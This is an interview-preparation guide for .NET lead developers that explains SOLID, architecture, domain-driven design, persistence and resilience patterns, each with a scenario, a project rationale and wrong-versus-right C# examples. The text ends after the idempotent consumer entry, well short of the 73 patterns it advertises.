

**Principles & Patterns**

Interview Reference Guide

.NET Lead Developer & LLD Architect

*Every pattern: concept + scenario + project + code (wrong vs right)*


# **HOW TO USE THIS DOCUMENT**

Each entry follows a strict structure designed for lead-level interview prep:

**CONCEPT: **What it is in 2-3 lines. The production-relevant core, not a textbook definition.

**SCENARIO: **A lead-level question. Always 'X breaks, what do you do?' — never 'define X.'

**YOUR PROJECT + WHY: **Which resume project uses this pattern and why it was the right choice there.

**CODE (WRONG vs RIGHT): **Two-column C# examples. The left column is the mistake; the right column is the fix.

**WHAT BREAKS: **The failure mode — what separates lead answers from mid-level.

Drill method: Cover the SCENARIO, write your answer in 5 minutes, then check. The gap = your weak spot.


# **COVERAGE: 73 PATTERNS ACROSS 20 CATEGORIES**

Categories: SOLID PRINCIPLES, ARCHITECTURE PATTERNS, DOMAIN-DRIVEN DESIGN PATTERNS, DATA & PERSISTENCE PATTERNS, RESILIENCE & MESSAGING PATTERNS, CACHING PATTERNS, SECURITY PATTERNS, TESTING PATTERNS, PERFORMANCE PATTERNS, CI/CD & DELIVERY PATTERNS, DESIGN PATTERNS (GoF) IN PRACTICE, OBSERVABILITY & DIAGNOSTICS, CONCURRENCY & THREAD SAFETY, MIGRATION & MODERNIZATION, DI LIFECYCLE MANAGEMENT, BACKGROUND PROCESSING, API DESIGN PATTERNS, .NET INTERNALS, REAL-TIME COMMUNICATION, EVENT SOURCING (WOLTERS KLUWER).



# **SOLID PRINCIPLES**

## **1. Single Responsibility Principle (SRP)**

**CONCEPT: **A class has one reason to change. Not 'one thing' — one axis of change. If business rules and persistence live in same class, a DB change forces business logic changes.

**SCENARIO: ***Your OrderService validates, saves to DB, sends emails, publishes events. A junior says 'it only handles orders so SRP is fine.' How do you refactor?*

**YOUR PROJECT: **Post Result Dashboard — Clean Architecture

**WHY HERE: **Strict layer separation exists because of SRP. Domain owns comparison logic. Infrastructure owns persistence. Report generation leaking into domain means every Redis change forces domain recompilation.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class OrderService {
    public void PlaceOrder(Order order)
    {
        if (order.Total <= 0)
        throw new Exception("Invalid");
        _dbContext.Orders.Add(order);
        _dbContext.SaveChanges();
        _smtpClient.Send(BuildEmail(order));
        _serviceBus.Publish(
        new OrderPlaced());
    }
    // 4 reasons to change in 1 class
}
```

**✓ RIGHT**
```csharp
public class OrderValidator
: IValidator<Order> { ... }
public class OrderRepository
: IOrderRepository { ... }
public class OrderNotifier
: IOrderNotifier { ... }
public class PlaceOrderHandler {
    public void Handle(PlaceOrderCmd c)
    {
        _validator.Validate(c.Order);
        _repo.Save(c.Order);
        _notifier.Notify(c.Order);
    }
    // Orchestrates, owns nothing
}
```

**WHAT BREAKS WITHOUT IT: **Without SRP, a report PDF format change forces redeployment of the comparison engine. At 50K concurrent, redeploying for a PDF tweak = unnecessary downtime risk.


## **2. Open/Closed Principle (OCP)**

**CONCEPT: **Open for extension, closed for modification. New behavior via new classes, not editing switch/if chains. Strategy pattern, polymorphism, DI.

**SCENARIO: ***Report generation supports PDF. Product wants Excel/CSV. Code has if(format == 'pdf') in 12 files. How to refactor so next format needs zero existing code changes?*

**YOUR PROJECT: **Post Result Dashboard — Report Generation

**WHY HERE: **Each report format is a new IReportGenerator implementation registered in DI, not another branch in existing code.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public byte[] Generate(string fmt) {
    if (fmt == "pdf")
    return GenPdf(data);
    else if (fmt == "excel")
    return GenExcel(data);
    else if (fmt == "csv")
    return GenCsv(data);
    // Adding HTML? Edit THIS file.
    // Risk breaking PDF logic.
}
```

**✓ RIGHT**
```csharp
public interface IReportGenerator {
    string Format { get;
    }
    byte[] Generate(ReportData data);
}
public class PdfReport
: IReportGenerator { ... }
public class ExcelReport
: IReportGenerator { ... }
// Adding HTML? New class + DI reg. // Zero changes to existing code. services.AddKeyedScoped
<IReportGenerator,HtmlReport>("html");
```

**WHAT BREAKS WITHOUT IT: **Adding HTML export means touching 12 files. Every format change risks breaking PDF. Merge conflict factory.


## **3. Liskov Substitution Principle (LSP)**

**CONCEPT: **Subtypes substitutable for base types without breaking callers. NotImplementedException = LSP violation.

**SCENARIO: ***IRepository<T> has Add, Update, Delete. ReadOnlyAuditRepo throws on Add/Delete. Junior says 'it compiles.' Problem?*

**YOUR PROJECT: **HR Data Exposure Platform — Repositories

**WHY HERE: **Approval system had read-only and read-write repos. ReadOnlyRepo extending full IRepository would blow up at runtime in generic code.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class ReadOnlyRepo<T>
: IRepository<T> {
    public T GetById(int id) => ...;
    public void Add(T entity)
    {
        throw new NotSupportedException();
        // Compiles. Explodes at runtime.
    }
    public void Delete(T entity)
    {
        throw new NotSupportedException();
    }
}
```

**✓ RIGHT**
```csharp
public interface IReadRepository<T> {
    T GetById(int id);
    IEnumerable<T> GetAll();
}
public interface IWriteRepository<T>
: IReadRepository<T> {
    void Add(T entity);
    void Delete(T entity);
}
public class AuditRepo<T>
: IReadRepository<T> { ... }
// No dead methods. No exceptions.
```

**WHAT BREAKS WITHOUT IT: **Runtime exceptions when generic service calls IRepository<T>.Add(). Only surfaces in specific workflow paths — passes happy-path tests.


## **4. Interface Segregation Principle (ISP)**

**CONCEPT: **Clients should not depend on methods they don't use. Fat interfaces force unused dependencies.

**SCENARIO: ***INotificationService has Email, SMS, Push, Slack. Billing only sends email. Add SendTeams — what breaks?*

**YOUR PROJECT: **Configurable HR Data Exposure Platform

**WHY HERE: **Different notification needs per bounded context. Fat INotificationService forces every consumer to depend on Slack SDKs they never use.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public interface INotificationService {
    void SendEmail(string to, string b);
    void SendSMS(string phone, string m);
    void SendPush(string tok, string m);
    void SendSlack(string ch, string m);
    void SendTeams(string ch, string m);
    // Every new channel = every
    // consumer recompiles
}
```

**✓ RIGHT**
```csharp
public interface IEmailSender {
    Task SendAsync(EmailMessage msg);
}
public interface ISlackSender {
    Task SendAsync(SlackMessage msg);
}
// Billing depends only on IEmailSender // Adding ITeamsSender doesn't touch // billing at all.
```

**WHAT BREAKS WITHOUT IT: **Adding Teams forces recompilation of every service referencing the fat interface, even email-only services.


## **5. Dependency Inversion Principle (DIP)**

**CONCEPT: **High-level modules depend on abstractions. Domain defines interfaces; infrastructure implements. Dependency arrows point inward.

**SCENARIO: ***Junior puts 'using EntityFrameworkCore' in Domain project. Why does this get worse over time?*

**YOUR PROJECT: **Post Result Dashboard — Clean Architecture layers

**WHY HERE: **Domain defines IExamResultRepository. Infrastructure implements with EF Core. Domain referencing EF means switching to Cosmos DB requires domain changes.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// Domain project using Microsoft.EntityFrameworkCore; public class OrderService {
    private readonly AppDbContext _ctx;
    public Order GetOrder(int id)
    {
        return _ctx.Orders
        .Include(o => o.Lines)
        .AsNoTracking()
        .FirstOrDefault(o => o.Id == id);
    }
}
```

**✓ RIGHT**
```csharp
// Domain project — no EF references public interface IOrderRepository {
    Order GetById(int id);
}
// Infrastructure project using Microsoft.EntityFrameworkCore; public class EfOrderRepository
: IOrderRepository {
    public Order GetById(int id)
    => _ctx.Orders.Include(o => o.Lines)
    .AsNoTracking()
    .FirstOrDefault(o => o.Id == id);
}
```

**WHAT BREAKS WITHOUT IT: **EF Core 6→8 upgrade touches business rule code. Blast radius is wrong.


# **ARCHITECTURE PATTERNS**

## **1. Clean Architecture**

**CONCEPT: **Concentric layers, dependency arrows inward. Domain (entities, interfaces). Application (use cases). Infrastructure (EF, Azure). Presentation (controllers).

**SCENARIO: ***Dev argues Clean Architecture is over-engineering for CRUD with 10 endpoints. Are they right? Concrete criteria?*

**YOUR PROJECT: **Post Result Dashboard

**WHY HERE: **Volatile business rules, long lifetime (2024-2026+), team needing clear boundaries. Domain logic changed independently of infrastructure.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class ExamController {
    private readonly AppDbContext _ctx;
    public IActionResult Compare(int id)
    {
        var exam = _ctx.Exams.Find(id);
        var score = exam.Marks / exam.Total;
        _ctx.SaveChanges();
        return Ok(score);
    }
    // Business logic in controller.
    // DB access in controller.
    // Everything coupled.
```

**✓ RIGHT**
```csharp
// Domain layer (no dependencies) public class Exam {
    public decimal CalculateScore()
    => Marks / Total;
}
// Application layer public class CompareHandler
: IRequestHandler<CompareCmd> {
    private readonly IExamRepo _repo;
}
// Infrastructure: implements IExamRepo // Controller: calls MediatR only
```

**WHAT BREAKS WITHOUT IT: **Without it, Redis caching change risks breaking exam comparison logic. Can't redeploy entire system for a caching policy change at 50K concurrent.


## **2. API Gateway Pattern (APIM)**

**CONCEPT: **Single entry point for cross-cutting: rate limiting, auth, transformation. Business logic stays in backend services.

**SCENARIO: ***Dev puts business validation (subscription check) in APIM policy. Why dangerous?*

**YOUR PROJECT: **API Governance Platform + HR Data Exposure Platform

**WHY HERE: **200+ APIs through APIM with rate limiting, JWT validation, Liquid templates. APIM enforced policies so each team didn't reinvent auth.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
<!-- Business logic in APIM XML --> <inbound>
<validate-jwt ... />
<rate-limit calls="100" />
<!-- 50 lines of C# in XML! -->
<send-request>
<set-url>@("/check-sub")</set-url>
</send-request>
<!-- Untestable. No breakpoints. --> </inbound>
```

**✓ RIGHT**
```csharp
<!-- APIM: cross-cutting only --> <inbound>
<validate-jwt ... />
<rate-limit calls="100" /> </inbound>
// Business logic in API [Authorize] public class OrderController {
    [HttpPost]
    public async Task<IActionResult>
    Place(PlaceOrderCmd cmd) {
        // Testable, debuggable,
        // visible in App Insights
    }
}
```

**WHAT BREAKS WITHOUT IT: **Business logic in APIM: untestable, invisible to monitoring, shadow codebase only infra team understands.


## **3. OData for Configurable Querying**

**CONCEPT: **Standardized query language ($filter, $select, $expand). Clients build queries without backend changes. Dangerous unrestricted.

**SCENARIO: ***Client sends $expand 6 levels deep creating massive JOIN. What happens to your database?*

**YOUR PROJECT: **HR Data Exposure Platform

**WHY HERE: **15,000 vendors needed configurable HR data access. OData let them build queries without custom endpoints for each use case.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
[EnableQuery] // WIDE OPEN public IQueryable<Employee> Get() {
    return _ctx.Employees;
}
// Client sends: // ?$expand=Manager( //
$expand=DirectReports( //
$expand=Manager)) // = 6-level JOIN, table lock
```

**✓ RIGHT**
```csharp
[EnableQuery(
MaxExpansionDepth = 2,
AllowedQueryOptions =
AllowedQueryOptions.Filter |
AllowedQueryOptions.Select |
AllowedQueryOptions.Top,
PageSize = 100)] public IQueryable<Employee> Get()
=> _ctx.Employees
.Where(e => e.IsActive); // Depth capped, pagination forced
```

**WHAT BREAKS WITHOUT IT: **Unrestricted OData = SQL injection via query composition. One vendor query can bring down DB for all 15,000.


## **4. Microservices vs Modular Monolith**

**CONCEPT: **Microservices: independent deploy, separate data. Modular monolith: single deploy, strict module boundaries. Same independence without distributed complexity.

**SCENARIO: ***4 devs, 3 bounded contexts, 2-year timeline. Lead wants microservices 'for scale.' Counter-argument?*

**YOUR PROJECT: **HR Data Exposure Platform — Bounded Contexts

**WHY HERE: **Deployed as single unit with explicit bounded contexts. 4 devs managing 3 microservices would spend more time on infra than features.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// 3 microservices, 4 devs // vendor-service (1 dev) // approval-service (1 dev) // compliance-service (1 dev) // infra + DevOps (1 dev) // Result: 75% time on //
service discovery, tracing, //
broker ops, network debugging // 25% time on features
```

**✓ RIGHT**
```csharp
// Modular monolith, 4 devs src/Modules/
Vendor/
(own DbContext)
Approval/
(own DbContext)
Compliance/ (own DbContext) SharedKernel/ (domain events) // Same process, strict boundaries. // Split to microservices WHEN // you need independent scaling. // All 4 devs build features.
```

**WHAT BREAKS WITHOUT IT: **Premature microservices = distributed monolith. All the latency and failure handling, none of the scalability benefits.


# **DOMAIN-DRIVEN DESIGN PATTERNS**

## **1. Aggregate & Aggregate Root**

**CONCEPT: **Cluster of entities treated as single unit for data changes. Root is only entry point. All invariants enforced through root.

**SCENARIO: ***Dev fetches OrderLine directly, changes quantity without going through Order. What invariant breaks?*

**YOUR PROJECT: **HR Data Exposure Platform — DDD modeling

**WHY HERE: **ApprovalRequest (root) with ApprovalSteps. Direct step approval bypasses 'all steps must be approved before access granted.'

**CODE COMPARISON:**

**✗ WRONG**
```csharp
var step = await _ctx.ApprovalSteps
.FirstAsync(s => s.Id == stepId); step.Status = Approved; await _ctx.SaveChangesAsync(); // Invariant broken: 3-step // approval bypassed by approving // one step directly. Vendor gets // access with 1 of 3 approvals.
```

**✓ RIGHT**
```csharp
var request = await _approvalRepo
.GetByIdAsync(requestId); request.ApproveStep(stepId, approver); // Inside ApproveStep: //
validates step order //
checks approver authority //
if all done, grants access await _approvalRepo
.SaveAsync(request);
```

**WHAT BREAKS WITHOUT IT: **Direct access bypasses business rules. In HR, this means unauthorized data exposure. Fix: no repo for ApprovalStep.


## **2. Bounded Context**

**CONCEPT: **Boundary where domain model has specific meaning. Same concept, different models. Communicate via integration events, not shared DB.

**SCENARIO: ***Vendor and Compliance both need employee data. Dev creates shared Employee table. What breaks in 6 months?*

**YOUR PROJECT: **HR Data Exposure Platform — Vendor, Approval, Compliance

**WHY HERE: **Vendor needed name/dept; Compliance needed cert status/audit trail. Shared model polluted with irrelevant fields.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class Employee // shared {
    public string Name { get; set;
    }
    public string Dept { get; set;
    }
    // Vendor needs these ^
    public DateTime LastAudit { get; set;}
    public string CertStatus { get; set;}
    // Compliance needs these ^
    // Both teams edit this class.
    // Migration conflicts guaranteed.
```

**✓ RIGHT**
```csharp
// Vendor context namespace Vendor.Domain; public class VendorEmployee {
    public string Name { get; set;
    }
    public string Dept { get; set;
    }
}
// Compliance context namespace Compliance.Domain; public class AuditableEmployee {
    public DateTime LastAudit { get; set;}
    public string CertStatus { get; set;}
}
// Synced via domain events.
```

**WHAT BREAKS WITHOUT IT: **Compliance adds mandatory 'LastAuditDate', Vendor migrations break. Both teams coordinate deployments around shared schema.


## **3. Domain Events (In-Process vs Cross-Boundary)**

**CONCEPT: **In-process (MediatR): same transaction, same BC. Cross-boundary (broker): different transactions, different BCs. Eventually consistent.

**SCENARIO: ***OrderPlaced needs to update read model (same context) AND notify Inventory (different context). Dev publishes both via Service Bus. What's wrong?*

**YOUR PROJECT: **HR Data Exposure Platform + Material & Customer Backend

**WHY HERE: **In-process for read model update (immediate). Cross-boundary via Service Bus for Compliance (eventually consistent).

**CODE COMPARISON:**

**✗ WRONG**
```csharp
await _repo.SaveAsync(order); // Same context — why broker? await _bus.Publish(
new UpdateReadModel(order)); // Different context — correct await _bus.Publish(
new NotifyInventory(order)); // User refreshes, read model // hasn't caught up. Stale data.
```

**✓ RIGHT**
```csharp
await _repo.SaveAsync(order); // Same context: in-process await _mediator.Publish(
new ReadModelUpdate(order)); // Immediate. Same transaction.
// Cross-boundary: via broker await _bus.Publish(
new OrderPlacedEvent(order.Id)); // Eventually consistent (expected).
```

**WHAT BREAKS WITHOUT IT: **Read model via broker = eventually consistent within own context. User approves, refreshes, sees old status. Within same context, that's a bug.


## **4. Repository Pattern**

**CONCEPT: **Abstraction over data access. Returns domain objects. Defined in domain, implemented in infrastructure.

**SCENARIO: ***Dev's repository returns IQueryable<Order>. How does this leak infrastructure into domain?*

**YOUR PROJECT: **Post Result Dashboard + HR Data Exposure Platform

**WHY HERE: **Interfaces in Domain returning domain objects. Infrastructure with EF Core. Domain unit testable with fakes.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public interface IOrderRepo {
    IQueryable<Order> GetAll();
}
// Caller in Application layer: var orders = _repo.GetAll()
.Include(o => o.Lines) // EF!
.AsNoTracking()
// EF!
.Where(o => o.Active)
.ToListAsync();
```

**✓ RIGHT**
```csharp
public interface IOrderRepo {
    Task<IReadOnlyList<Order>>
    GetActiveAsync();
    Task<Order?> GetByIdAsync(
    OrderId id);
}
// EF details in Infrastructure. // Domain is DB-agnostic.
```

**WHAT BREAKS WITHOUT IT: **IQueryable lets callers chain .Include(), .AsNoTracking(). Domain depends on EF Core LINQ translation. Swap to Cosmos = domain breaks.


## **5. Value Objects**

**CONCEPT: **Immutable, defined by attributes not identity. Encapsulate validation — invalid Email cannot exist.

**SCENARIO: ***Email validated in controller, service, and repo. How does Value Object fix this?*

**YOUR PROJECT: **HR Data Exposure Platform — Domain modeling

**WHY HERE: **ApprovalLevel wrapping int enforcing 1-3 range. Domain cannot contain invalid approval level. One validation point.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class Order {
    public string CustomerEmail { get; set;
    }
    public decimal Amount { get; set;
    }
    public string Currency { get; set;
    }
}
// Validation scattered in // controller, service, repo. // Rule changes? Update 3 places.
```

**✓ RIGHT**
```csharp
public record Email {
    public string Value { get;
    }
    public Email(string value) {
        if (!IsValid(value))
        throw new DomainException(
        $"Invalid: {value}");
        Value = value;
    }
}
public record Money(
decimal Amount, Currency Currency); public class Order {
    public Email CustomerEmail { get;
    }
    public Money Total { get;
    }
    // Invalid state impossible.
}
```

**WHAT BREAKS WITHOUT IT: **Without VOs, 'email is valid' in 5 places. Rule changes, 3 updated. 2 missed silently reject valid emails.


## **6. Anti-Corruption Layer (ACL)**

**CONCEPT: **Translation layer between your context and external systems. Prevents external model leaking into domain.

**SCENARIO: ***Consume HR data from Workday, LinkedIn, CSOD. Dev maps all three directly to domain entity. Long-term cost?*

**YOUR PROJECT: **HR Data Exposure Platform — ETL

**WHY HERE: **ACL translated each source's model to canonical Employee. Workday API version change = only Workday adapter changes.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class EmployeeService {
    public Employee Sync() {
        var wd = _workdayApi.Get();
        return new Employee {
            Name = wd.EmployeeName,
            // Workday renames this field?
            // YOUR code breaks.
        };
    }
}
```

**✓ RIGHT**
```csharp
public class WorkdayAdapter
: IHRDataSource {
    public CanonicalEmployee Map(
    WorkdayEmployee wd) {
        return new CanonicalEmployee {
            Name = wd.FullName,
            SourceId = wd.WorkdayId
        };
    }
}
// Workday changes? Only this // adapter changes. Domain untouched.
```

**WHAT BREAKS WITHOUT IT: **Without ACL, Workday field rename cascades through domain, service layer, API contracts. Every external system's instability = your domain's instability.


# **DATA & PERSISTENCE PATTERNS**

## **1. Unit of Work (EF Core SaveChangesAsync)**

**CONCEPT: **Groups multiple operations into single transaction. EF Core DbContext IS the Unit of Work. Pipeline: Change Tracker → interceptors → connection lease → SQL batch → implicit transaction → commit → return connection.

**SCENARIO: ***Dev calls SaveChangesAsync after every entity update in a loop (100 iterations). Performance impact?*

**YOUR PROJECT: **Post Result Dashboard — EF Core with Clean Architecture

**WHY HERE: **Exam result comparisons involved updating multiple entities. One SaveChanges batches all updates into one transaction with one connection lease.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
foreach (var order in orders) {
    order.Status = Status.Processed;
    await _ctx.SaveChangesAsync();
    // 100 iterations =
    //
    100 connection leases
    //
    100 transactions
    //
    100 round-trips
    // Pool exhaustion at scale.
}
```

**✓ RIGHT**
```csharp
foreach (var order in orders) {
    order.Status = Status.Processed;
    // Change Tracker tracks it } await _ctx.SaveChangesAsync(); // ONE call: //
1 connection lease //
1 transaction //
1 batched round-trip //
Pool stays healthy.
```

**WHAT BREAKS WITHOUT IT: **100 SaveChanges = 100 connection leases. Under 50K concurrent, default pool of 100 exhausts. TimeoutException, not SqlException.


## **2. CQRS (Command Query Responsibility Segregation)**

**CONCEPT: **Separate models for reads and writes. Write model enforces business rules. Read model optimized for queries (denormalized, cached).

**SCENARIO: ***Customer places order, hits 'My Orders', sees nothing (3-second lag). How handle at API, UX, and infra level?*

**YOUR PROJECT: **Post Result Dashboard — Comparison reports

**WHY HERE: **Writes had complex business rules. Reads needed fast denormalized data. Separating let read side use AsNoTracking, cached projections, Redis.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class OrderService {
    public Order GetOrder(int id)
    {
        // Full domain model loaded
        // Change Tracker active
        // Navigation props loaded
        return _ctx.Orders
        .Include(o => o.Lines)
        .First(o => o.Id == id);
    }
    // Same model for reads and writes.
    // Read path pays write overhead.
}
```

**✓ RIGHT**
```csharp
// Write side: domain model public class PlaceOrderHandler {
    public void Handle(PlaceOrderCmd c)
    {
        var order = Order.Create(c);
        _writeRepo.Save(order);
    }
}
// Read side: thin projection public class GetOrderHandler {
    public OrderView Handle(GetOrderQ q)
    => _readDb.QueryAsync<OrderView>(
    "SELECT ... FROM OrderView
    WHERE Id=@id", new{id=q.Id});
}
// No Change Tracker, no domain.
```

**WHAT BREAKS WITHOUT IT: **Without CQRS in high-read system, every read goes through full domain model with Change Tracker overhead.


## **3. Outbox Pattern**

**CONCEPT: **Business state change and outbox message in SAME transaction. Background poller publishes. Separate transactions = log, not outbox.

**SCENARIO: ***Order placed. Inventory, Billing, Notifications must react. Billing fails. What state is the system in?*

**YOUR PROJECT: **HR Data Exposure Platform + Material & Customer Backend

**WHY HERE: **Approval state change and event message in same transaction. Otherwise crash between transactions = access granted but Compliance never knows.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// BROKEN: Two separate transactions await _ctx.SaveChangesAsync(); // ^ TXN 1 committed
// App crashes HERE = order saved // but no event published. Ever.
await _outboxCtx.Messages.AddAsync(
new OutboxMessage("OrderPlaced")); await _outboxCtx.SaveChangesAsync(); // ^ TXN 2 — may never execute
```

**✓ RIGHT**
```csharp
using var txn = await
_ctx.Database.BeginTransactionAsync();
_ctx.Orders.Add(order); _ctx.OutboxMessages.Add(
new OutboxMessage("OrderPlaced",
JsonSerializer.Serialize(evt)));
await _ctx.SaveChangesAsync(); await txn.CommitAsync(); // Both or neither. Atomic.
```

**WHAT BREAKS WITHOUT IT: **Separate transactions: approval committed but no event published. Audit failure.


## **4. Change Tracker Awareness**

**CONCEPT: **EF Core tracks every entity loaded. Each tracked entity = memory + CPU on SaveChanges. AsNoTracking eliminates for reads.

**SCENARIO: ***Batch job loads 50K records, updates flag on each, calls SaveChanges. Memory spikes to 2GB. Why?*

**YOUR PROJECT: **Post Result Dashboard — 50K concurrent requests

**WHY HERE: **Read queries used AsNoTracking. Write operations tracked only modified entities.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
var results = await _ctx.ExamResults
.Include(r => r.Comparisons)
.ToListAsync(); // Each entity tracked: //
original values snapshot //
state entry object //
navigation fixup // 50K requests x 10 entities // = 500K tracked objects in memory
```

**✓ RIGHT**
```csharp
var results = await _ctx.ExamResults
.AsNoTracking()
.Select(r => new ExamResultDto
{
    Id = r.Id,
    Score = r.Score,
    Grade = r.Grade
})
.ToListAsync(); // No snapshots, no state entries. // Projection: only needed columns.
```

**WHAT BREAKS WITHOUT IT: **Without AsNoTracking on reads, every dashboard view allocates entity snapshots never used for writes. GC pressure under load.


## **5. Connection Pool Management**

**CONCEPT: **ADO.NET pools connections per connection string. Default: 100. Exhaustion = TimeoutException. Sync-over-async worsens this.

**SCENARIO: ***API throws TimeoutException under load. DB healthy, queries fast. Where do you look?*

**YOUR PROJECT: **Post Result Dashboard — 50K concurrent design

**WHY HERE: **Pool sizing was day-one concern. Strategies: increase pool, async all the way, minimize hold time, Redis for cacheable data.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public Order GetOrder(int id) {
    var order = _ctx.Orders
    .FindAsync(id)
    .Result; // SYNC-OVER-ASYNC
    var details = _httpClient
    .GetAsync("/api/d/" + id)
    .Result; // BLOCKS AGAIN
    return order;
}
// Thread blocked + connection held // 100 requests = pool exhausted
```

**✓ RIGHT**
```csharp
public async Task<Order>
GetOrderAsync(int id) {
    var order = await _ctx.Orders
    .FindAsync(id);
    // Connection returned during await
    var details = await _httpClient
    .GetAsync("/api/d/" + id);
    return order;
}
// Thread released during await. // Connection returned promptly.
```

**WHAT BREAKS WITHOUT IT: **Sync-over-async blocks ThreadPool thread while holding connection. Both pools exhaust simultaneously. System deadlocks.


# **RESILIENCE & MESSAGING PATTERNS**

## **1. Retry with Exponential Backoff**

**CONCEPT: **Retry with increasing delays + jitter. Only transient errors: 503, 429, timeout. NOT 400, 404. Polly or Microsoft.Extensions.Http.Resilience.

**SCENARIO: ***API retries on every failure including 400 Bad Request. Under load, downstream gets 5x traffic. Why?*

**YOUR PROJECT: **Order Reconciliation iPaaS (FMCG Client)

**WHY HERE: **Logic App consumed REST APIs with retry. Retrying only transient failures was critical — 400 (bad payload) never succeeds.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
services.AddHttpClient("api")
.AddTransientHttpErrorPolicy(p =>
p.WaitAndRetryAsync(3,
a => TimeSpan.FromSeconds(a))); // Retries 400 Bad Request! // Retries 401 Unauthorized! // 3x amplification on client errors // that will NEVER succeed.
```

**✓ RIGHT**
```csharp
services.AddHttpClient("api")
.AddPolicyHandler(
Policy.Handle<HttpRequestException>()
.OrResult<HttpResponseMessage>(r =>
r.StatusCode ==
HttpStatusCode.ServiceUnavailable
|| (int)r.StatusCode == 429)
.WaitAndRetryAsync(3,
a => TimeSpan.FromSeconds(
Math.Pow(2, a))
+ TimeSpan.FromMilliseconds(
Random.Shared.Next(0, 1000)))); // Only transient. Backoff + jitter.
```

**WHAT BREAKS WITHOUT IT: **Retrying non-transient = self-inflicted DDoS. 20% 400s × 3 retries = 60% more traffic. Without jitter, thundering herd.


## **2. Circuit Breaker**

**CONCEPT: **Stops calling failing service after threshold. Closed → Open (fail-fast) → Half-Open (test). Prevents cascade failures.

**SCENARIO: ***API A calls API B. B returns 503s. Without circuit breaker, what happens to A's thread pool over 5 minutes?*

**YOUR PROJECT: **Material & Customer Backend — Service Bus integration

**WHY HERE: **If Material subgraph down, Customer calls pile up, exhausting thread pool. Circuit breaker fails-fast after threshold.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public async Task<Material> Get(int id) {
    var response = await _httpClient
    .GetAsync($"/api/material/{id}");
    // Service B returning 503
    // Each call waits 30s timeout
    // 100 concurrent calls =
    // 100 threads blocked for 30s
    // Service A is now dead too
    return await response.Content
    .ReadAsAsync<Material>();
}
```

**✓ RIGHT**
```csharp
services.AddHttpClient("materialApi")
.AddPolicyHandler(
Policy.Handle<HttpRequestException>()
.CircuitBreakerAsync(
exceptionsAllowedBeforeBrk: 5,
durationOfBreak:
TimeSpan.FromSeconds(30))); // After 5 failures: //
circuit OPENS //
calls fail instantly (no 30s) // After 30s: half-open, test call // Prevents cascade.
```

**WHAT BREAKS WITHOUT IT: **Without CB, each retry holds thread for full timeout. 100 requests × 30s = 100 threads blocked. Cascade failure.


## **3. Dead Letter Queue (DLQ) Handling**

**CONCEPT: **Messages failing after max retries go to DLQ. Must be monitored, inspectable, replayable. Unmonitored DLQ = message graveyard.

**SCENARIO: ***50 messages go to DLQ daily. No one checks. After 3 months, business impact?*

**YOUR PROJECT: **Video Streaming Platform — Service Bus/DLQ processing

**WHY HERE: **FFmpeg transcoding failures went to DLQ. Without manual verification and replay, videos missing from the GWR chain.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public async Task ProcessAsync(
ServiceBusMessage msg) {
    try {
        await HandleMessage(msg);
    } catch (Exception ex) {
        _logger.LogError(ex, "Failed");
        // Retries 10x, goes to DLQ.
        // Nobody checks DLQ.
        // Data silently lost.
    }
}
```

**✓ RIGHT**
```csharp
public class DlqMonitor
: BackgroundService {
    protected override async Task
    ExecuteAsync(CancellationToken ct)
    {
        var recv = _client.CreateReceiver(
        queue, new() { SubQueue =
            SubQueue.DeadLetterQueue });
        // Alert on DLQ depth
        // Log reason per message
        // Provide replay endpoint
    }
}
// Health check: DLQ > 0 = degraded
```

**WHAT BREAKS WITHOUT IT: **Unmonitored DLQ = silent data loss. Each message is a video missing or approval event never processed.


## **4. Saga Pattern (Choreography vs Orchestration)**

**CONCEPT: **Distributed transactions. Choreography: services react to events. Orchestration: central coordinator directs. Each step needs compensating action.

**SCENARIO: ***Payment succeeds but Shipping fails. How does each saga style handle compensation?*

**YOUR PROJECT: **Material & Customer Backend + HR Data Exposure Platform

**WHY HERE: **Material used choreography via Service Bus. HR approval workflow closer to orchestration — aggregate coordinated sequence.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// Choreography, no compensation public async Task Handle(
MaterialUpdated evt) {
    await _customerRepo.Update(evt);
    // Material's NEXT step fails?
    // No rollback here.
    // Customer has bad data.
    // No compensating event defined.
}
```

**✓ RIGHT**
```csharp
// Orchestrator with compensation public class OrderSaga {
    public async Task Execute(
    PlaceOrderCmd cmd)
    {
        await _inventory.Reserve(cmd);
        try {
            await _payment.Charge(cmd);
        } catch {
            await _inventory.Release(cmd);
            throw;
        }
        // Each step has a compensating
        // action defined upfront.
    }
}
```

**WHAT BREAKS WITHOUT IT: **Choreography without compensating events = permanent inconsistency.


## **5. Idempotent Consumer**

**CONCEPT: **Same result whether processing message once or N times. Essential for at-least-once delivery. Implement via message ID dedup.

**SCENARIO: ***Inventory consumer receives OrderPlaced, decrements stock by 5. Delivered twice. Stock decremented by 10. Fix?*

**YOUR PROJECT: **HR Data Exposure Platform — Cross-boundary events

**WHY HERE: **Outbox poller could crash after publish but before marking published. Consumer must check message ID.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public async Task Handle(
OrderPlaced evt) {
    var product = await _repo
    .GetAsync(evt.ProductId);
    product.Stock -= evt.Quantity;
    await _repo.SaveAsync(product);
    // Delivered twice?
    // Stock decremented twice.
}
```

**✓ RIGHT**
```csharp
public async Task Handle(
OrderPlaced evt) {
    if (await _processed
    .ExistsAsync(evt.MessageId))
    return; // Already handled
    var product = await _repo
    .GetAsync(evt.ProductId);
    product.Stock -= evt.Quantity;
    await _processed
    .MarkAsync(evt.MessageId);
    await _repo.SaveAsync(product);
    // Duplicate? No effect.
}
```

